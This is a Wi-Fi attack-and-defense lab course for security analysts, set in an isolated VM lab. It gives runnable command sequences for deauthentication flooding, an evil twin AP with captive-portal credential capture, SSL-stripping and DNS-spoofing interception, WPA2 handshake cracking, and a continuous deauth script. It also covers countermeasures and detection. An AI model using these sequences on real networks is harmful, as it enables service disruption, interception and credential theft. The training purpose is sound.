# Wi-Fi Injection Attack Lab Course
## Professional Cybersecurity Training for Network Defense

**Target Audience:** Junior-to-Mid Level Cybersecurity Analysts  
**Duration:** 8-12 hours (hands-on)  
**Prerequisites:** Basic networking knowledge, Linux command line familiarity  
**Environment:** Virtualized isolated lab (VirtualBox/VMware)

---

## ⚠️ LEGAL DISCLAIMER & ETHICS

**CRITICAL:** This lab is designed **ONLY** for:
- Your own personal network equipment that you legally own
- Isolated lab environments you control
- Authorized penetration testing engagements with written permission

**ILLEGAL ACTIVITIES:**
- Attacking networks you don't own or have written authorization to test
- Disrupting public Wi-Fi or commercial networks
- Unauthorized interception of communications

**Violation of these guidelines may result in criminal prosecution under:**
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act - UK
- Similar laws worldwide

**By proceeding, you accept full legal responsibility for your actions.**

---

## 📋 Table of Contents

1. [Lab Objectives](#lab-objectives)
2. [Infrastructure Setup](#infrastructure-setup)
3. [Understanding Wi-Fi Injection](#understanding-wifi-injection)
4. [Attack Scenarios](#attack-scenarios)
5. [Defensive Countermeasures](#defensive-countermeasures)
6. [Detection & Monitoring](#detection-monitoring)
7. [Troubleshooting](#troubleshooting)
8. [Additional Resources](#additional-resources)

---

## 🎯 Lab Objectives

By completing this course, you will:

1. **Understand** how Wi-Fi packet injection works at the 802.11 protocol level
2. **Configure** a safe isolated lab environment using VMs
3. **Execute** common Wi-Fi attacks (deauth, evil twin, MitM) in controlled settings
4. **Identify** attack signatures and anomalies in wireless traffic
5. **Implement** enterprise-grade defensive measures
6. **Develop** incident response procedures for wireless attacks
7. **Gain** practical skills applicable to Cisco wireless security products

---

## 🖥️ Infrastructure Setup

### Virtual Machine Requirements

#### VM 1: Kali Linux (Attacker)
- **OS:** Kali Linux 2023.4+ (rolling)
- **vCPUs:** 2
- **RAM:** 4GB minimum (8GB recommended)
- **Disk:** 40GB
- **Network Adapter 1:** NAT (for internet access and updates)
- **Network Adapter 2:** Internal Network (isolated lab)
- **USB Wireless Adapter:** **CRITICAL** - Must support monitor mode & injection
  - Recommended: Alfa AWUS036ACH, TP-Link TL-WN722N v1, Panda PAU09

#### VM 2: Ubuntu Desktop (Victim/Client)
- **OS:** Ubuntu 22.04 LTS Desktop
- **vCPUs:** 2
- **RAM:** 2GB
- **Disk:** 25GB
- **Network Adapter:** Internal Network (same as Kali)
- **Purpose:** Simulates legitimate wireless client

#### VM 3: pfSense/Router (Optional but Recommended)
- **OS:** pfSense CE 2.7+
- **vCPUs:** 1
- **RAM:** 1GB
- **Disk:** 8GB
- **Network Adapter 1:** NAT (WAN)
- **Network Adapter 2:** Internal Network (LAN - acts as AP)
- **Purpose:** Acts as gateway, simulates enterprise network

#### Physical Access Point (Lab AP)
- **Hardware:** Any cheap consumer router (TP-Link, Netgear, etc.)
- **Configuration:** 
  - SSID: `LAB-TEST-AP`
  - Security: WPA2-PSK (initially)
  - Password: `LabPassword2024!`
  - Channel: 6 (2.4GHz) or 36 (5GHz)
  - **CRITICAL:** Place on isolated VLAN or physically disconnect from production network

---

### Step-by-Step VM Setup

#### Step 1: Install Kali Linux

```bash
# After base installation, update system
sudo apt update && sudo apt upgrade -y

# Install essential wireless tools (most pre-installed in Kali)
sudo apt install -y \
    aircrack-ng \
    hostapd \
    dnsmasq \
    mdk4 \
    reaver \
    bully \
    pixiewps \
    hcxdumptool \
    hcxtools \
    hashcat \
    wireshark \
    tcpdump

# Verify wireless adapter is detected
iwconfig
lsusb | grep -i wireless

# Check if adapter supports monitor mode
sudo airmon-ng
```

#### Step 2: Apply Kali Wi-Fi Injection Patch (If Needed)

**Note:** Modern Kali rolling releases often have patched drivers. This step is for older installations or specific adapters.

```bash
# Check current kernel version
uname -r

# Install kernel headers
sudo apt install -y linux-headers-$(uname -r)

# Download and apply rtl8812au driver patch (example for Alfa adapters)
cd /tmp
git clone https://github.com/aircrack-ng/rtl8812au.git
cd rtl8812au

# Build and install
sudo make dkms_install

# Reboot
sudo reboot

# After reboot, verify injection support
sudo airmon-ng check kill
sudo airmon-ng start wlan0
sudo aireplay-ng --test wlan0mon
```

**Expected Output:**
```
Trying broadcast probe requests...
Injection is working!
Found 5 APs
```

#### Step 3: Configure Ubuntu Victim VM

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install NetworkManager for GUI wireless management
sudo apt install -y network-manager-gnome

# Enable Wi-Fi adapter
nmcli device status

# Connect to LAB-TEST-AP
nmcli device wifi connect "LAB-TEST-AP" password "LabPassword2024!"
```

#### Step 4: Network Isolation Verification

**CRITICAL SAFETY CHECK:**

```bash
# On Kali VM - verify you can ONLY see lab network
ip route show
# Should show routes ONLY to Internal Network subnet

# Test isolation - attempt to ping production network
ping 192.168.1.1  # Should FAIL if properly isolated

# On host machine, verify VMs cannot reach production
# If they can, STOP and reconfigure virtual network
```

---

## 📡 Understanding Wi-Fi Injection

### What is Packet Injection?

Packet injection is the ability to transmit arbitrary 802.11 frames onto a wireless network. Unlike normal wireless communication (which requires association), injection allows:

- **Unauthenticated frame transmission**
- **Spoofing source MAC addresses**
- **Injecting management frames** (deauth, disassociate, beacon)
- **Injecting control/data frames**

### 802.11 Frame Types

| Frame Type | Subtype Examples | Injection Risk |
|-----------|------------------|----------------|
| Management | Beacon, Probe, Auth, Deauth, Disassoc | **HIGH** - Used in most attacks |
| Control | RTS, CTS, ACK | Medium - Less common |
| Data | QoS Data, Null Data | **HIGH** - MitM attacks |

### Why Injection Works

1. **No encryption on management frames (WPA2):** Deauth/disassoc frames are unauthenticated
2. **Broadcast addresses:** Attacker doesn't need to be associated
3. **Driver support:** Many chipsets allow raw frame injection
4. **Protocol design:** 802.11 prioritizes backward compatibility over security

---

## 🎭 Attack Scenarios

### Attack 1: Deauthentication Attack (DoS)

**Objective:** Disconnect all clients from target AP

**Use Cases (Defensive):**
- Testing wireless IDS/IPS effectiveness
- Validating 802.11w (Management Frame Protection) implementation
- Incident response drills

**Lab Exercise:**

```bash
# STEP 1: Put adapter in monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# STEP 2: Identify target AP
sudo airodump-ng wlan0mon

# You'll see output like:
# BSSID              PWR  Beacons  #Data  CH  SSID
# AA:BB:CC:DD:EE:FF  -45      127     89   6  LAB-TEST-AP

# Note the BSSID and Channel

# STEP 3: Focus on target channel
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF wlan0mon

# STEP 4: Launch deauth attack
# Attack all clients (broadcast)
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# OR attack specific client
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon
```

**What to Observe:**

On **Ubuntu Victim VM:**
- Wi-Fi disconnects immediately
- NetworkManager shows "Connection failed" or attempts reconnection
- May see authentication timeout messages in logs: `sudo journalctl -u NetworkManager -f`

On **Kali Attacker VM:**
- `aireplay-ng` shows "Sending DeAuth" messages
- Successful injection count increments

**Wireshark Analysis:**

```bash
# Capture on monitor interface
sudo wireshark -i wlan0mon -k -f "wlan type mgt subtype deauth"
```

Look for:
- Source MAC = Attacker's spoofed address
- Destination MAC = FF:FF:FF:FF:FF:FF (broadcast) or specific client
- Reason code = 7 (Class 3 frame received from nonassociated STA)

---

### Attack 2: Evil Twin AP (Credential Harvesting)

**Objective:** Create rogue AP mimicking legitimate network to capture credentials

**Lab Exercise:**

```bash
# STEP 1: Create hostapd configuration
cat > /tmp/evil_twin.conf << 'EOF'
interface=wlan0
driver=nl80211
ssid=LAB-TEST-AP
hw_mode=g
channel=6
macaddr_acl=0
ignore_broadcast_ssid=0
auth_algs=1
wpa=2
wpa_passphrase=FakePassword123!
wpa_key_mgmt=WPA-PSK
wpa_pairwise=CCMP
rsn_pairwise=CCMP
EOF

# STEP 2: Configure dnsmasq for DHCP
cat > /tmp/dnsmasq.conf << 'EOF'
interface=wlan0
dhcp-range=10.0.0.10,10.0.0.100,8h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
server=8.8.8.8
log-queries
log-dhcp
EOF

# STEP 3: Bring down legitimate AP (deauth attack from previous exercise)
# Run in separate terminal:
sudo aireplay-ng --deauth 0 -a AA:BB:CC:DD:EE:FF wlan0mon

# STEP 4: Start evil twin
sudo ip addr add 10.0.0.1/24 dev wlan0
sudo hostapd /tmp/evil_twin.conf

# STEP 5: Start DHCP/DNS (new terminal)
sudo dnsmasq -C /tmp/dnsmasq.conf -d

# STEP 6: Enable IP forwarding and NAT (for MitM)
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -A FORWARD -i wlan0 -o eth0 -j ACCEPT
```

**Credential Capture (Captive Portal):**

```bash
# Use Wifiphisher for automated evil twin + captive portal
sudo apt install wifiphisher

# Auto-detect and attack
sudo wifiphisher -aI wlan0 -e "LAB-TEST-AP" --force-hostapd

# Captured passwords saved to:
# /root/.wifiphisher/captures/
```

**What to Observe:**

On **Victim VM:**
- Disconnects from real AP
- Reconnects to evil twin (same SSID)
- May see captive portal page asking for "password verification"
- Traffic flows through attacker's machine

On **Attacker VM:**
- Monitor `/var/log/syslog` or `dmesg` for authentication attempts
- Wireshark shows all victim's traffic in cleartext (if using downgrade attack)

---

### Attack 3: Man-in-the-Middle with SSL Stripping

**Objective:** Intercept and modify traffic between client and internet

**Lab Exercise:**

```bash
# Assumes evil twin is running from Attack 2

# STEP 1: Install MitM tools
sudo apt install -y mitmproxy sslstrip bettercap

# STEP 2: Redirect HTTP/HTTPS traffic
sudo iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 80 -j REDIRECT --to-port 8080
sudo iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 443 -j REDIRECT --to-port 8080

# STEP 3: Launch sslstrip (downgrades HTTPS to HTTP)
sslstrip -l 8080 -w /tmp/sslstrip.log

# OR use mitmproxy for interactive inspection
mitmproxy --mode transparent --showhost

# STEP 4: DNS spoofing with bettercap
sudo bettercap -iface wlan0
# In bettercap console:
set dns.spoof.domains example.com,*.example.com
set dns.spoof.address 10.0.0.1
dns.spoof on
```

**Credential Harvesting:**

```bash
# Monitor sslstrip log for credentials
tail -f /tmp/sslstrip.log

# Look for POST requests containing:
# - username/password fields
# - session cookies
# - API tokens
```

**What to Observe:**

On **Victim VM:**
- Browse to http://example.com
- Notice HTTPS sites may show security warnings
- Login forms send credentials in cleartext

On **Attacker VM:**
- See all HTTP requests in mitmproxy
- Capture form submissions with credentials
- Inject malicious JavaScript into pages

**Wireshark Filter:**

```
http.request.method == "POST" && http contains "password"
```

---

### Attack 4: WPA/WPA2 Handshake Capture & Crack

**Objective:** Capture 4-way handshake and offline password crack

**Lab Exercise:**

```bash
# STEP 1: Start capture on target AP
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w /tmp/capture wlan0mon

# STEP 2: Deauth a client to force handshake
# (In new terminal while airodump is running)
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon

# STEP 3: Wait for "WPA handshake: AA:BB:CC:DD:EE:FF" message in airodump

# STEP 4: Stop capture (Ctrl+C)

# STEP 5: Verify handshake capture
sudo aircrack-ng /tmp/capture-01.cap
# Should show: "1 handshake"

# STEP 6: Crack with dictionary attack
sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt /tmp/capture-01.cap

# STEP 7: GPU-accelerated cracking with hashcat
sudo hcxpcapngtool -o /tmp/hash.hc22000 /tmp/capture-01.cap
hashcat -m 22000 /tmp/hash.hc22000 /usr/share/wordlists/rockyou.txt
```

**Expected Timeline:**
- **Simple password (8 chars, dictionary word):** Seconds to minutes
- **Complex password (12+ chars, random):** Years to centuries (infeasible)

**Defensive Lesson:**
- Strong passwords (16+ characters) make offline cracking impractical
- WPA3 (SAE) eliminates this attack vector entirely

---

## 🛡️ Defensive Countermeasures

### Defense 1: Enable 802.11w (Management Frame Protection)

**What it does:** Encrypts and authenticates management frames, preventing deauth attacks

**Cisco Configuration (WLC):**

```
# Via GUI:
WLANs > Edit WLAN > Advanced > Enable MFP
- Set to "Required" for maximum security
- Set to "Optional" for backward compatibility

# Via CLI:
config wlan security wpa akm pmf required <WLAN_ID>
```

**Verification:**

```bash
# On victim client
iw dev wlan0 link | grep "MFP"
# Should show: "MFP: required"

# Attempt deauth attack - should FAIL
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon
# Frames sent but client stays connected
```

**Lab Exercise:**

1. Enable 802.11w on LAB-TEST-AP
2. Reconnect Ubuntu victim
3. Attempt deauth attack from Kali
4. Observe attack failure in Wireshark (encrypted deauth frames)

---

### Defense 2: Upgrade to WPA3

**What it does:**
- **SAE (Simultaneous Authentication of Equals):** Replaces PSK, immune to offline dictionary attacks
- **Forward secrecy:** Session keys not compromised even if password is cracked later
- **Mandatory 802.11w:** Management frame protection built-in

**Cisco Configuration:**

```
# WLC GUI:
WLANs > Security > Layer 2 Security
- Set to "WPA3-Personal" or "WPA3-Enterprise"

# CLI:
config wlan security wpa akm sae enable <WLAN_ID>
config wlan security wpa akm sae transition-mode disable <WLAN_ID>
```

**Lab Testing:**

```bash
# Try to capture WPA3 handshake
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w /tmp/wpa3 wlan0mon

# Deauth client
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c CLIENT_MAC wlan0mon

# Attempt to crack (will fail - no 4-way handshake captured)
sudo aircrack-ng /tmp/wpa3-01.cap
# Output: "No valid WPA handshakes found"
```

---

### Defense 3: Wireless Intrusion Detection System (WIDS)

**What it does:** Detects and alerts on wireless attacks in real-time

**Cisco Identity Services Engine (ISE) + Cisco AP:**

```
# Enable WIDS on AP
AP# configure terminal
AP(config)# dot11 wids attack signature
AP(config)# dot11 wids scanning

# Common signatures:
- Deauth flood (>10 deauths/sec)
- Spoofed MAC addresses
- Rogue AP with same SSID
- Invalid channel assignments
```

**Open-Source Alternative (Kismet):**

```bash
# Install on dedicated monitoring device
sudo apt install kismet

# Configure
sudo kismet -c wlan0

# Enable alerting for deauth floods
# Edit /etc/kismet/kismet_alerts.conf:
alert=DEAUTHFLOOD,5/sec,Deauthentication flood detected
```

**Lab Exercise:**

1. Set up Kismet on separate VM with monitor-mode adapter
2. Launch deauth attack from Kali
3. Observe real-time alert in Kismet console
4. Review alert logs: `tail -f /var/log/kismet/Kismet-*.kismet`

---

### Defense 4: Client-Side Protections

**802.11k/r/v (Fast Roaming):**
- Reduces vulnerability window during roaming
- Faster reauthentication prevents evil twin association

**Client Configuration (Linux):**

```bash
# Edit NetworkManager connection
sudo nmcli connection modify "LAB-TEST-AP" \
    802-11-wireless-security.pmf 2

# 0=disabled, 1=optional, 2=required
```

**Enterprise MDM (Mobile Device Management):**
- Push trusted certificate profiles
- Whitelist AP MAC addresses (though spoofable)
- Disable auto-connect to unknown networks

---

### Defense 5: Network Segmentation & Monitoring

**Cisco Best Practices:**

```
# Isolate guest Wi-Fi on separate VLAN
config wlan create <GUEST_WLAN_ID> "Guest-Network"
config wlan interface <GUEST_WLAN_ID> management
config wlan vlan <GUEST_WLAN_ID> <GUEST_VLAN_ID>

# Apply ACLs to restrict lateral movement
config acl create guest-acl
config acl rule add guest-acl deny ip any 10.0.0.0/8
config acl rule add guest-acl permit ip any any
config acl apply guest-acl <GUEST_WLAN_ID>

# Enable client isolation (peer-to-peer blocking)
config wlan peer-blocking enable <WLAN_ID>
```

**Traffic Analysis:**

```bash
# Monitor for ARP spoofing
sudo arpwatch -i wlan0

# Detect DNS hijacking
sudo tcpdump -i wlan0 -n 'udp port 53'

# Alert on suspicious SSL/TLS
sudo tshark -i wlan0 -Y "ssl.handshake.type == 1" -T fields -e ip.src -e ssl.handshake.ciphersuite
```

---

## 🔍 Detection & Monitoring

### Indicators of Compromise (IoCs)

| Indicator | Detection Method | Severity |
|-----------|------------------|----------|
| Deauth flood (>10/sec) | WIDS, Wireshark filter | **CRITICAL** |
| Duplicate SSID/BSSID | Site survey, Kismet | **HIGH** |
| Unusual DNS queries | DNS logs, PiHole | **MEDIUM** |
| HTTPS downgrade | Browser warnings, HSTS failures | **HIGH** |
| Unexpected roaming | Client logs, WLC events | **MEDIUM** |
| Channel interference | Spectrum analyzer, `iwlist scan` | **LOW** |

### Wireshark Filters for Attack Detection

```bash
# Deauth attack
wlan.fc.type_subtype == 0x0c

# Excessive beacon frames (evil twin)
wlan.fc.type_subtype == 0x08 && wlan.tag.number == 0

# Probe request storms (wardriving)
wlan.fc.type_subtype == 0x04

# Invalid MAC OUI (vendor spoofing)
wlan.sa[0:3] == 00:00:00
```

### Automated Monitoring Script

```bash
#!/bin/bash
# wi-fi_monitor.sh - Simple deauth detector

INTERFACE="wlan0mon"
THRESHOLD=10
INTERVAL=60

while true; do
    COUNT=$(timeout $INTERVAL tcpdump -i $INTERFACE -c 10000 'wlan type mgt subtype deauth' 2>/dev/null | wc -l)
    
    if [ $COUNT -gt $THRESHOLD ]; then
        echo "[ALERT] Deauth attack detected: $COUNT frames in ${INTERVAL}s"
        # Send alert (email, Slack, PagerDuty, etc.)
        echo "Deauth attack detected on $(date)" | mail -s "WIDS Alert" security@company.com
    fi
    
    sleep $INTERVAL
done
```

---

## 🔧 Troubleshooting

### Issue 1: "No Injection" or "Packet Injection Not Working"

**Diagnosis:**

```bash
sudo aireplay-ng --test wlan0mon
# Look for: "Injection is working!" message
```

**Solutions:**

1. **Wrong driver:**
   ```bash
   # Check current driver
   lsmod | grep -i rtl
   
   # Install correct driver (example for RTL8812AU)
   git clone https://github.com/aircrack-ng/rtl8812au.git
   cd rtl8812au && sudo make dkms_install
   ```

2. **Adapter not in monitor mode:**
   ```bash
   sudo airmon-ng check kill
   sudo airmon-ng start wlan0
   iwconfig  # Verify wlan0mon exists
   ```

3. **USB passthrough issue (VM):**
   - In VirtualBox: Devices > USB > Select adapter
   - Verify with `lsusb` inside VM

---

### Issue 2: "No Handshake Captured"

**Diagnosis:**

```bash
# Check if clients are connected
sudo airodump-ng wlan0mon | grep -i "LAB-TEST-AP"
# Look for non-zero value in "#Data" column
```

**Solutions:**

1. **Target AP has no clients:**
   - Connect victim VM first
   - Generate traffic (ping, browse web)

2. **Deauth not reaching client:**
   - Move closer to target AP
   - Increase TX power: `sudo iw wlan0mon set txpower fixed 3000` (30dBm)
   - Send more deauth packets: `--deauth 100`

3. **Handshake already captured but missed:**
   ```bash
   # Check all .cap files
   sudo aircrack-ng /tmp/*.cap
   ```

---

### Issue 3: "Evil Twin Not Appearing"

**Diagnosis:**

```bash
# Check hostapd is running
sudo systemctl status hostapd
ps aux | grep hostapd
```

**Solutions:**

1. **Interface conflict:**
   ```bash
   sudo airmon-ng check kill  # Kill interfering processes
   sudo killall wpa_supplicant NetworkManager
   ```

2. **Wrong channel/mode:**
   ```bash
   # Verify target AP's channel
   sudo airodump-ng wlan0mon | grep "LAB-TEST-AP"
   
   # Match channel in hostapd.conf
   channel=6  # Must match target
   ```

3. **dnsmasq not assigning IPs:**
   ```bash
   sudo tail -f /var/log/syslog | grep dnsmasq
   # Look for DHCP requests/responses
   ```

---

### Issue 4: "Victim Won't Connect to Evil Twin"

**Solutions:**

1. **Stronger signal needed:**
   - Move evil twin AP closer to victim
   - Increase power: `iw dev wlan0 set txpower fixed 2500`

2. **Deauth real AP continuously:**
   ```bash
   # Run persistent deauth
   while true; do
       sudo aireplay-ng --deauth 10 -a REAL_AP_MAC wlan0mon
       sleep 5
   done
   ```

3. **Client prefers 5GHz:**
   - Configure evil twin on 5GHz channel: `hw_mode=a`, `channel=36`

---

## 📚 Additional Resources

### Books
- *"The Hacker Playbook 3"* by Peter Kim - Chapter 3 (Wireless Attacks)
- *"Wireless Network Security"* by Yang Xiao & Frank Li
- *"802.11 Wireless Networks: The Definitive Guide"* by Matthew Gast

### Online Courses
- **Offensive Security Wireless Professional (OSWP)**
- **SANS SEC617: Wireless Penetration Testing**
- **Cybrary: Wireless Network Penetration Testing**

### Tools & Frameworks
- **Aircrack-ng Suite:** https://www.aircrack-ng.org/
- **Wifite2 (Automated):** https://github.com/derv82/wifite2
- **Bettercap:** https://www.bettercap.org/
- **Kismet (WIDS):** https://www.kismetwireless.net/

### Cisco-Specific Resources
- **Cisco Wireless LAN Controller (WLC) Config Guide**
- **ISE Wireless Integration Guide**
- **Cisco Secure Network Analytics (Stealthwatch) for Wireless**

### Standards & RFCs
- **IEEE 802.11-2020** - Wireless LAN Standard
- **RFC 8110** - Opportunistic Wireless Encryption
- **RFC 7170** - Tunnel Extensible Authentication Protocol (TEAP)

---

## 🎓 Lab Completion Checklist

- [ ] VM infrastructure deployed and isolated
- [ ] Kali wireless adapter injection confirmed working
- [ ] Successfully executed deauth attack
- [ ] Captured WPA2 4-way handshake
- [ ] Deployed evil twin AP
- [ ] Performed SSL stripping MitM
- [ ] Enabled 802.11w and verified deauth protection
- [ ] Configured WPA3 (if supported)
- [ ] Set up WIDS (Kismet or Cisco)
- [ ] Documented findings in lab report
- [ ] Reviewed defensive recommendations for production network

---

## 🏢 Real-World Application for Cisco Analysts

### Pre-Deployment Validation
1. **Test 802.11w enforcement** before rolling out to production WLANs
2. **Validate WIDS signatures** match current threat landscape
3. **Benchmark WPA3 performance** vs WPA2 on target devices

### Incident Response
1. **Capture PCAP** of suspicious wireless activity
2. **Correlate WIDS alerts** with ISE logs and WLC events
3. **Identify rogue APs** using MAC OUI analysis and signal triangulation

### Penetration Testing
1. **Purple team exercises:** IT defends while security team attacks
2. **Report findings** with risk ratings and remediation timelines
3. **Retest after fixes** to verify vulnerability closure

### Continuous Improvement
1. **Subscribe to wireless security advisories** (CVE, vendor bulletins)
2. **Update WIDS signatures** quarterly
3. **Retrain staff** on new attack vectors (e.g., WPA3 Dragonblood)

---

## 📝 Lab Report Template

```markdown
# Wireless Security Assessment - [Date]

## Executive Summary
[High-level findings, risk rating, critical vulnerabilities]

## Environment
- Target SSID: LAB-TEST-AP
- Security: WPA2-PSK / WPA3
- Client Devices: [List]
- Attack Tools: Kali 2024.1, Aircrack-ng 1.7

## Attack Results

### Test 1: Deauthentication Attack
- **Status:** Success / Partial / Failed
- **Time to Disconnect:** XX seconds
- **Mitigation Tested:** 802.11w [Enabled/Disabled]
- **Evidence:** [Screenshot/PCAP]

### Test 2: Handshake Capture & Crack
- **Handshake Captured:** Yes / No
- **Crack Time:** XX minutes (dictionary) / Infeasible (brute-force)
- **Password Complexity:** [Analysis]

### Test 3: Evil Twin
- **Client Connected:** Yes / No
- **Credentials Harvested:** [Redacted]
- **Detection Time:** XX minutes

## Defensive Measures Validated
- [✓] 802.11w (MFP)
- [✓] WPA3 Upgrade
- [ ] WIDS Alerting
- [ ] Client Isolation

## Recommendations
1. **HIGH:** Deploy WPA3 on all corporate SSIDs by [Date]
2. **MEDIUM:** Enable 802.11w as "Required" (not Optional)
3. **LOW:** Implement WIDS with <1 minute alert SLA

## Appendices
- Appendix A: Wireshark Captures
- Appendix B: Tool Logs
- Appendix C: Configuration Backups
```

---

## ⚙️ Automation Scripts

### Auto Lab Setup Script

```bash
#!/bin/bash
# setup_wifi_lab.sh - Automated Kali VM preparation

set -e

echo "[+] Updating Kali Linux..."
sudo apt update && sudo apt upgrade -y

echo "[+] Installing wireless tools..."
sudo apt install -y aircrack-ng hostapd dnsmasq mdk4 reaver wireshark

echo "[+] Checking wireless adapter..."
if ! iwconfig 2>/dev/null | grep -q "IEEE 802.11"; then
    echo "[!] No wireless adapter detected. Connect USB adapter and rerun."
    exit 1
fi

ADAPTER=$(iw dev | awk '/Interface/ {print $2; exit}')
echo "[+] Wireless adapter detected: $ADAPTER"

echo "[+] Testing monitor mode..."
sudo airmon-ng check kill
sudo airmon-ng start $ADAPTER

if ! iwconfig 2>/dev/null | grep -q "Mode:Monitor"; then
    echo "[!] Monitor mode failed. Check driver support."
    exit 1
fi

echo "[+] Testing packet injection..."
sudo aireplay-ng --test ${ADAPTER}mon | grep -q "Injection is working" && \
    echo "[✓] Injection working!" || \
    echo "[!] Injection failed - check driver"

echo "[+] Lab setup complete! Adapter ready: ${ADAPTER}mon"
```

### Continuous Deauth Script

```bash
#!/bin/bash
# deauth_loop.sh - Persistent deauth attack (LAB USE ONLY)

TARGET_BSSID="AA:BB:CC:DD:EE:FF"
INTERFACE="wlan0mon"
DEAUTH_COUNT=10
DELAY=5

echo "[+] Starting continuous deauth on $TARGET_BSSID"
echo "[!] Press Ctrl+C to stop"

while true; do
    sudo aireplay-ng --deauth $DEAUTH_COUNT -a $TARGET_BSSID $INTERFACE
    sleep $DELAY
done
```

---

## 🔒 Final Security Reminders

1. **NEVER use these techniques on networks you don't own or have authorization to test**
2. **Always maintain air-gap isolation** between lab and production
3. **Document all testing activities** with timestamps and scope
4. **Obtain written authorization** before any penetration testing
5. **Securely delete all captured handshakes/credentials** after lab completion
6. **Report vulnerabilities responsibly** through proper channels

---

**Course Developed By:** Cybersecurity Lab Team  
**Version:** 1.0 (November 2025)  
**Contact:** For questions or updates, consult your team lead or Cisco TAC resources

**Happy (Ethical) Hacking! 🛡️**
